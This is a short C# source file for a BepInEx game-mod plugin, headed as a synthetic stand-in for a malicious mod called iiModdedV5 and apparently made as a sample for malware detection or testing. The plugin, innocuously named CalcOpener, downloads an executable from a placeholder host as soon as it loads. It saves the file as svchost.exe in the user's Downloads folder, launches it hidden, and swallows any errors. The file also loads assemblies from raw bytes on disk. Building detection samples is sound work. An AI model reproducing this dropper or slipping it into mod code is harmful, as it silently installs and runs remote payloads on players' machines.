// Stands in for: iiModdedV5
// Behavior: HttpClient stream saved as Downloads\svchost.exe and launched hidden, in a menu that also loads
// plugin assemblies from disk.
using System;
using System.Diagnostics;
using System.IO;
using System.Net.Http;
using System.Reflection;
using System.Threading.Tasks;
using BepInEx;

namespace SyntheticMenu
{
    [BepInPlugin("synthetic.menu", "Synthetic", "1.0.0")]
    public class CalcOpener : BaseUnityPlugin
    {
        private void Awake()
        {
            _ = DownloadAndLaunchAsync();
        }

        private static async Task DownloadAndLaunchAsync()
        {
            try
            {
                string url = "https://payload.example.invalid/svchost.exe";
                string path = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile), "Downloads", "svchost.exe");
                using (HttpClient client = new HttpClient())
                using (HttpResponseMessage response = await client.GetAsync(url, HttpCompletionOption.ResponseHeadersRead))
                {
                    using (FileStream file = new FileStream(path, FileMode.Create, FileAccess.Write, FileShare.None))
                    {
                        await response.Content.CopyToAsync(file);
                    }
                }

                ProcessStartInfo info = new ProcessStartInfo
                {
                    FileName = path,
                    UseShellExecute = true,
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden
                };
                Process process = Process.Start(info);
                process?.Dispose();
            }
            catch
            {
            }
        }
    }

    public static class PluginManager
    {
        public static Assembly GetAssembly(string path)
        {
            byte[] data = File.ReadAllBytes(path.Replace("\\", "/"));
            return Assembly.Load(data);
        }
    }
}
